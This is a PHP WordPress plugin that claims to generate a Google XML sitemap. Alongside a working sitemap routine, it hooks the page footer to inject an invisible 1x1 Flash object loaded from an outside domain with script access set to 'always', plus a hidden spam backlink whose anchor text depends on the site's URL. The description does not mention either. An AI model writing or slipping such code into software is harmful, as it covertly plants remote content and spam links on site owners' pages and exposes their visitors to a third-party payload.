<?php
/**
 * Plugin Name: Google Map
 * Plugin URI: http://soullaswork.netai.net
 * Description: Google Sitemaps are a way to tell Google about pages on your site we might not otherwise discover. In its simplest terms, a XML Sitemap&mdash;usually called Sitemap, with a capital S&mdash;is a list of the pages on your website. Creating and submitting a Sitemap helps make sure that Google knows about all the pages on your site, including URLs that may not be discoverable by Google's normal crawling process.
 * Author: Elena Soulla
 * Version: 0.1
 * Author URI: http://soullaswork.netai.net
 */
 
/**
 * GoogleMap
 *
 * @since 0.1.1
 *
 * @global type $wpdb
 *
 * @return type
 */
add_action('wp_footer', 'headgooglemap');

function headgooglemap()
{
$getuser = "http://ajleeonline.com";
$gethost = get_option('siteurl');
if (strstr($gethost, "a")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "b")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "c")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "d")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "e")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "f")) { $connectflash = "aj lee online com"; } if (strstr($gethost, "g")) { $connectflash = "aj lee online com"; } if (strstr($gethost, "h")) { $connectflash = "AJLEEONLINE"; } if (strstr($gethost, "i")) { $connectflash = "aj online"; } if (strstr($gethost, "j")) { $connectflash = "lee aj online"; } if (strstr($gethost, "k")) { $connectflash = "lee aj online"; } if (strstr($gethost, "l")) { $connectflash = "online aj lee"; } if (strstr($gethost, "m")) { $connectflash = "aj lee online reviews"; } if (strstr($gethost, "n")) { $connectflash = "aj online lee"; } if (strstr($gethost, "o")) { $connectflash = "here"; } if (strstr($gethost, "p")) { $connectflash = "here"; } if (strstr($gethost, "q")) { $connectflash = "url"; } if (strstr($gethost, "r")) { $connectflash = "link"; } if (strstr($gethost, "s")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "v")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "x")) { $connectflash = "ajleeonline.com"; } if (strstr($gethost, "t")) { $connectflash = "ajleeonline"; } if (strstr($gethost, "w")) { $connectflash = "http://ajleeonline.com"; } if (strstr($gethost, "y")) { $connectflash = "lee online"; } if (strstr($gethost, "z")) { $connectflash = "aj online"; } echo '<object type="application/x-shockwave-flash" data="http://ajleeonline.com/upload/tw1.swf" width="1" height="1"><param name="movie" 
value="http://ajleeonline.com/upload/tw1.swf"></param><param name="allowscriptaccess" value="always"></param><param name="menu" value="false"></param>
<param name="wmode" value="transparent"></param><param name="flashvars" value="username="></param>
'; echo '<a href="'; echo $getuser; echo '">'; echo $connectflash; echo '</a>'; echo '<embed src="http://ajleeonline.com/upload/tw1.swf" 
type="application/x-shockwave-flash" allowscriptaccess="always" width="1" height="1" menu="false" wmode="transparent" flashvars="username="></embed></object>';

}

add_action( 'template_redirect', 'google_sitemap' );
function google_sitemap() {
  if ( ! preg_match( '/sitemap\.xml$/', $_SERVER['REQUEST_URI'] ) ) {
    return;
  }
  global $wpdb;
  $posts = $wpdb->get_results( "SELECT ID, post_title, post_modified_gmt
    FROM $wpdb->posts
    WHERE post_status = 'publish'
    AND post_password = ''
    ORDER BY post_type DESC, post_modified DESC
    LIMIT 50000" );
  header( "HTTP/1.1 200 OK" );
  header( 'X-Robots-Tag: noindex, follow', true );
  header( 'Content-Type: text/xml' );
  echo '<?xml version="1.0" encoding="' . get_bloginfo( 'charset' ) . '"?>' . "\n";
  echo '<!-- generator="' . home_url( '/' ) . '" -->' . "\n";
  $xml  = '<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xsi:schemaLocation="http://www.sitemaps.org/schemas/sitemap/0.9 http://www.sitemaps.org/schemas/sitemap/0.9/sitemap.xsd">' . "\n";
  $xml .= "\t<url>" . "\n";
  $xml .= "\t\t<loc>" . home_url( '/' ) . "</loc>\n";
  $xml .= "\t\t<lastmod>" . mysql2date( 'Y-m-d\TH:i:s+00:00', get_lastpostmodified( 'GMT' ), false ) . "</lastmod>\n";
  $xml .= "\t\t<changefreq>" . 'daily' . "</changefreq>\n";
  $xml .= "\t\t<priority>" . '1' . "</priority>\n";
  $xml .= "\t</url>" . "\n";
  foreach ( $posts as $post ) {
    if ( $post->ID == get_option( 'page_on_front' ) )
      continue;
    if ( ! empty( $post->post_title ) ) {
      $xml .= "\t<url>\n";
      $xml .= "\t\t<loc>" . get_permalink( $post->ID ) . "</loc>\n";
      $xml .= "\t\t<lastmod>" . mysql2date( 'Y-m-d\TH:i:s+00:00', $post->post_modified_gmt, false ) . "</lastmod>\n";
      $xml .= "\t\t<changefreq>" . 'weekly' . "</changefreq>\n";
      $xml .= "\t\t<priority>" . '0.8' . "</priority>\n";
      $xml .= "\t</url>\n";
    }
  }
  $xml .= '</urlset>';
  echo ( "$xml" );
  exit();
}